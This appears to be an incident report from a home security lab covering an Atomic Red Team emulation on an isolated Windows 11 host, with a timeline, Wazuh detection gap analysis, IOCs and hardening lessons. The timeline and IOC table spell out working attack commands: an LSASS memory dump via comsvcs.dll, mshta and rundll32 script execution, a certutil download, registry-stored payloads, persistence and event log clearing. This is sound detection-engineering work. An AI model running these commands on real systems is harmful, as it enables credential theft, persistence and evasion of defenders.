# IR-2026-001: Living-off-the-Land Execution Chain on win-victim

| | |
|---|---|
| **Classification** | Simulated incident (adversary emulation with Atomic Red Team in an isolated lab) |
| **Severity** | Critical (credential access attempt by an administrator-level actor, persistence, log clearing) |
| **Host** | win-victim, 10.10.10.20, Windows 11 Enterprise 25H2 |
| **Account** | `WIN\mz298` (local administrator, elevated session) |
| **Window** | 2026-12-10 03:00:26 - 03:13:07 UTC (run id `20261210T030026Z`) |
| **Detection** | Wazuh 4.14.11; first alert 03:00:51 UTC (rule 100100); 14 distinct technique alerts |
| **Status** | Closed. Persistence removed 03:18:48 - 03:19:15 UTC and verified |
| **Analyst** | Home SOC Lab |

## 1. Executive summary
Over 13 minutes an elevated session on win-victim ran a sequence of built-in Windows tools to recon the host, execute obfuscated PowerShell, install four kinds of persistence (scheduled task, Run key, service, local account), attempt to dump LSASS memory, proxy-execute script code through signed binaries, download a file from an internal host and clear the Security event log. Every step was alerted in Wazuh. Five of the steps were invisible to the default ruleset and are detected only by custom rules written for this lab. The LSASS dump failed because LSA protection (RunAsPPL = 2, confirmed on the host) blocked access, but the attempt alone shows administrator-level compromise, so all credentials on the host are treated as exposed.

## 2. Timeline (UTC)

| Time | Event | Evidence (Wazuh rule / source) | ATT&CK |
|---|---|---|---|
| 03:00:51 | `cmd /c systeminfo & reg query ...Disk\Enum` | 100100 (custom), Sysmon 1 | T1082 |
| 03:01:34 | `net user`, `net localgroup`, `cmdkey /list`, `dir c:\Users` | 92031, Sysmon 1 | T1087.001 |
| 03:02:48 | `powershell.exe -e JgAgACgAZwBjAG0A...` (decoded: obfuscated `Write-Host`) | 92057 (lvl 12), 4104 | T1059.001, T1027 |
| 03:03:56 | `reg add HKCU\Software\Classes\AtomicRedTeam /v ART` with Base64 payload | 92041 (lvl 10), Sysmon 13 | T1112, T1027 |
| 03:04:07 | Payload read from registry, decoded with `FromBase64String`, run with `iex`; wrote `C:\Windows\Temp\art-marker.txt` | 91809 (lvl 10), 4104, Sysmon 11 | T1059.001, T1140 |
| 03:04:47 | `SCHTASKS /Create /SC ONCE /TN spawn /TR C:\windows\system32\cmd.exe /ST 20:10` | 60228, Security 4698, Sysmon 11 `Tasks\spawn` | T1053.005 |
| 03:06:01 | `REG ADD HKCU\...\CurrentVersion\Run /V "Atomic Red Team" /D C:\Windows\System32\calc.exe` | 92302, Sysmon 13 | T1547.001 |
| 03:06:58 | `sc.exe create AtomicTestService_CMD binPath= C:\AtomicRedTeam\atomics\T1543.003\bin\AtomicService.exe start=auto`, then started | 61138, 92307, System 7045 | T1543.003 |
| 03:08:03 | `net user /add "T1136.001_CMD"` (account created, enabled, added to Users) | 92040 (lvl 12), 60109, Security 4720/4722/4732 | T1136.001 |
| 03:09:02 / 03:09:10 | `rundll32.exe C:\windows\System32\comsvcs.dll MiniDump 824 %TEMP%\lsass-comsvcs.dmp full` (824 = lsass PID) | **100101 (custom, lvl 15)**, Sysmon 1, 4104 | T1003.001 |
| 03:10:09 | `rundll32 vbscript:"\..\mshtml,RunHTMLApplication "+...Run("calc.exe")` | **100102 (custom)**, Sysmon 1 | T1218.011 |
| 03:11:11 | `mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell -noexit -file ...\powershell.ps1""")` | **100103 (custom)**, Sysmon 1 | T1218.005 |
| 03:12:32 | `certutil -urlcache -split -f http://10.10.10.66:8000/atomic-test.txt C:\AtomicRedTeam\results\atomic-test.txt` | **100104 (custom)**, Sysmon 1/3, Zeek http, Suricata 86601 | T1105 |
| 03:13:10 | `wevtutil.exe cl Security` | 63103, Security 1102 | T1070.001 |
| 03:18:48 - 03:19:15 | Cleanup: task, Run key, service, account, registry payload, files removed | run-log `cleanup` rows | - |

## 3. Technical analysis

### 3.1 Execution and obfuscation
The encoded command was decoded from script block log 4104: the payload rebuilt `Write-Host` from string fragments (`'ie{0}' -f 'x'` resolves to `iex`) to defeat keyword matching. The second PowerShell stage stored a Base64 script under `HKCU\Software\Classes\AtomicRedTeam` and executed it in memory with `iex`. Fileless storage in the registry is invisible to file-based scanning; detection relied on Sysmon 13 plus script block logging.

### 3.2 Persistence (four mechanisms in seven minutes)
| Mechanism | Artifact |
|---|---|
| Scheduled task | `\spawn`, runs `cmd.exe` once at 20:10 |
| Run key | `HKU\<SID>\Software\Microsoft\Windows\CurrentVersion\Run` value `Atomic Red Team` |
| Service | `AtomicTestService_CMD`, auto-start, `C:\AtomicRedTeam\atomics\T1543.003\bin\AtomicService.exe` |
| Local account | `T1136.001_CMD`, enabled, member of Users |

### 3.3 Credential access attempt
`rundll32` called the `MiniDump` export of `comsvcs.dll` against PID 824 (lsass.exe). No Sysmon 10 (process access to lsass) and no `.dmp` file creation were recorded, in both runs. **Confirmed:** `HKLM\SYSTEM\CurrentControlSet\Control\Lsa` has `RunAsPPL = 2` and `RunAsPPLBoot = 2` (LSA protection on without UEFI lock, the Windows 11 default for new installs). A protected lsass refuses the handle, so the dump failed. **The attempt still matters**: `MiniDump` requires SeDebugPrivilege, i.e. the actor already had administrator rights. Memory analysis is covered in IR-2026-003.

### 3.4 Defense evasion via signed binaries
`rundll32` and `mshta` were used to run VBScript inline through Microsoft-signed binaries. `certutil`, a certificate tool, was used as a downloader. These binaries' hashes are legitimate Microsoft files, so **hash IOCs are useless here**; detection must rely on command-line behaviour.

### 3.5 Anti-forensics
The Security log was cleared at 03:13:10 (event 1102). Because Wazuh had already forwarded every Security event in near real time, the central copy was complete; local evidence on the host was lost.

## 4. Detection performance and gap analysis
- **Default Wazuh ruleset:** 8 of these 13 host steps raised technique-specific alerts.
- **Root cause of the misses:** built-in rule 92032 ("process started by cmd.exe", level 3) matches first and stops rule evaluation, so the rundll32, mshta, certutil and systeminfo events never reached a specific rule. The LSASS command line had no rule at all.
- **Fix:** five custom rules (100100-100104), each derived from a Sigma rule in `detections/sigma/`, attached to both 61603 and 92032. Live re-run: 13 of 13 host steps detected, with 0 hits outside the test windows.

## 5. Indicators of compromise

| Type | Value |
|---|---|
| Command line | `powershell.exe -e JgAgACgAZwBjAG0AIAAoACcAaQBlAHsAMAB9ACcA...` |
| Command line | `rundll32.exe C:\windows\System32\comsvcs.dll MiniDump <lsass pid> ... full` |
| Command line | `rundll32 vbscript:"\..\mshtml,RunHTMLApplication ...` |
| Command line | `mshta vbscript:Execute(...)` |
| URL | `http://10.10.10.66:8000/atomic-test.txt` (fetched by certutil) |
| Network | 10.10.10.66:8000/tcp (Python SimpleHTTP server, Suricata "ET INFO Python SimpleHTTP ServerBanner") |
| Registry | `HKCU\Software\Classes\AtomicRedTeam\ART` (Base64 payload) |
| Registry | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Atomic Red Team` |
| Scheduled task | `\spawn` |
| Service | `AtomicTestService_CMD` |
| Account | `T1136.001_CMD` |
| File | `C:\Windows\Temp\art-marker.txt`, `C:\AtomicRedTeam\results\atomic-test.txt` |

## 6. Root cause and impact
- **Root cause (simulated):** an interactive, elevated administrator session was available to the actor. Initial access is out of scope for this emulation.
- **Impact:** persistence on one host; credential theft attempted but blocked by LSA protection; no data exfiltration observed (no unexpected outbound flows in Zeek); local Security log destroyed.

## 7. Response actions
| Time (UTC) | Action |
|---|---|
| 03:18:48 - 03:19:15 | Removed scheduled task, Run key, service, account, registry payload and artifacts (`06-run-atomics.ps1 -Cleanup`) |
| after | Verified removal; win-victim network isolation confirmed (NAT adapter disconnected) |
| recommended | Reset credentials of every account with a session on win-victim (PB-03) |

## 8. Lessons learned and improvements
1. **Generic rules can hide specific ones.** Review rule ordering whenever a technique produces telemetry but no alert.
2. **Detect attempts, not only success.** The LSASS rule keys on the command line because a blocked dump leaves no access event.
3. **Central logging defeats local log clearing**: keep forwarding near real time and alert on 1102.
4. **Hardening:** keep LSA protection on, add Credential Guard, ASR rule "Block credential stealing from LSASS", WDAC/AppLocker rules for `mshta`, `rundll32` script protocols and `certutil -urlcache`.
5. **Least privilege:** the whole chain depended on an elevated session; remove standing local admin rights.

## Evidence
`atomic/results/run1-analysis.md`, `atomic/results/run2-scorecard.md`, `evidence/screenshots/week1-*`, `evidence/raw/run2-window.ndjson.gz` (not published), playbooks PB-01 and PB-03.
